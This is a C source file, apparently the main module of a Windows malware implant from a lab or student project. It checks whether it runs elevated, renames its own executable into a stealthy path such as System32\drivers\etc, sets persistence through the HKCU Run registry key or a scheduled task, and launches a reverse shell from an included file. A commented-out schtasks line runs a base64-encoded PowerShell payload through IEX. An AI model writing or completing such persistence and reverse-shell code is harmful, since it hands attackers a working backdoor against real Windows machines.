#define COBJMACROS
#include <winsock2.h>
#include <stdio.h>
#include <winreg.h>

#include "reverse_shell.c"
#include "task_scheduler.c"

wchar_t* destFileLocation;

TOKEN_ELEVATION_TYPE elevationType = TokenElevationTypeDefault;

void setProcessElevationType(){
    HANDLE hProcToken;

    OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &hProcToken);
    DWORD returnLenght = 0;
    GetTokenInformation(hProcToken, TokenElevationType, &elevationType, sizeof(elevationType), &returnLenght);
}

void moveFileToStealthLocation(char *currentPath){

    rename(currentPath, destFileLocation);
}

void addValueToRegistry(HKEY hkValue, LPCSTR *subKeyName, LPCSTR *valueName, LPCSTR *data){
    HKEY hKey;

    RegOpenKeyExA(hkValue, subKeyName, 0, KEY_WRITE, &hKey); // TODO: mettre HKEY_LOCAL_MACHINE si admin
    RegSetValueExA(hKey, valueName, 0, REG_SZ, data, strlen(data)+1);
    
    RegCloseKey(hKey);
}

int main(int argc, char** argv)
{
    
    setProcessElevationType();
    if (elevationType == TokenElevationTypeFull) {
        const wchar_t* windir = _wgetenv(L"WINDIR");
        swprintf(destFileLocation, MAX_PATH, L"%s\\System32\\drivers\\etc\\AAcontacts.exe", windir);

        moveFileToStealthLocation(argv[0]);
        // addValueToRegistry(HKEY_LOCAL_MACHINE, "SOFTWARE\\Classes\\.mp3", "ReverseShell", destFileLocation);
        // system("schtasks.exe /Create /F /TN \"AAAAAAAA\" /TR \"cmd /c start /min \\\"\\\" powershell.exe -Command IEX([System.Text.Encoding]::ASCII.GetString([System.Convert]::FromBase64String((Get-ItemProperty -Path HKCU:\\SOFTWARE\\ATOMIC-T1053.005).test)))\" /sc daily /st");
        createTask(destFileLocation);
    } else {
        destFileLocation = "C:\\Users\\lab\\Contacts\\contacts.exe"; // mettre dans system32 ou autre si admin
        moveFileToStealthLocation(argv[0]);
        addValueToRegistry(HKEY_CURRENT_USER, "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run", "ReverseShell", destFileLocation);
        startReverseShell();
    }

    return 0;
}